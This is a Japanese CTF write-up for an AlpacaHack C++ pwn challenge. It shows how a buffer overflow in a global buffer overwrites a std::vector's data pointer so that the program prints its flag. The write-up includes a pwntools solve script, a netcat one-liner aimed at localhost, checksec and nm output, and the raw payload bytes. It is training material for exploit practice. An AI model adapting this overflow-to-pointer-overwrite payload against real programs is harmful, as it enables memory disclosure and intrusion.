# ■ Writeup::cpp-pwn-1-struct-vector-struct
[c++ pwn: struct vector - AlpacaHack](https://alpacahack.com/daily/challenges/cpp-pwn-1-vector-struct)

# 1. Abstract
- `std::cin >> buf` でのBOFによる `v` の書き換え.
- `std::cout << v.data()` は `v.data()` が返す `_M_start` が指す文字列を出力する.
- BOFによって `v.data()` が返す `_M_start` をBOFによって `flag` を指すように書き換えることで `flag.txt` を出力させる.

OneLiner:
```sh
$ python -c 'from pwn import p64; import sys; sys.stdout.buffer.write(b"A" * (0x404350 - 0x404340) + p64(0x404380) + b"\n")' | nc localhost 1337
Alpaca{REDACTED}
```

`solve.py`:
```Python
from pwn import *

# _, HOST, PORT = 'nc localhost 1337'.split()
# io = remote(HOST, PORT)
io = process('./chal')

elf  = ELF('./chal')
buf  = elf.sym['buf']  # 0x404340
v    = elf.sym['v']    # 0x404350
flag = elf.sym['flag'] # 0x404380

offset = v - buf # 0x10
log.info(f'{offset = }')
log.info(f'flag@{hex(flag)}')

payload  = b'A' * offset
payload += p64(flag)

io.sendline(payload)
print(io.recvall().decode())
```

# 2. Explanation
## 2.1. 各グローバル変数のアドレス

```sh
$ pwn checksec ./chal
[*] '/home/arch/alpacahack/cpp-pwn-1-vector-struct/chal'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      Canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    SHSTK:      Enabled
    IBT:        Enabled
    Stripped:   No
```

No PIEによってグローバル変数のアドレスが固定である事がわかる.

これを踏まえて, `buf`, `v`, `flag` のアドレスを調べる.

```sh
$ nm -C ./chal | grep -E ' (buf|v|flag)$'
0000000000404340 B buf
0000000000404380 B flag
0000000000404350 B v
```

- `buf`@`0x404340`
- `v`@`0x404350`
- `flag`@`0x404380`

## 2.2. `buf` → `v` 間のオフセット
2.1. の結果から, `buf` の先頭アドレスから `v` の `_M_start` フィールドまでのオフセットがわかる.

`0x404350 - 0x404340 = 0x10(16)`.

## 2.3. payload

- `buf` → `v` のオフセットは `0x10`
- `flag` のアドレスは `0x404380`

材料が揃ったので, payloadを構築していく.

payloadには `0x10` サイズのpaddingと, `flag` アドレス(little-endian)を含めれば良い.

実際のpayloadのバイト列は以下のようになる.

`\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x80\x43\x40\x00\x00\x00\x00\x00\x0a`
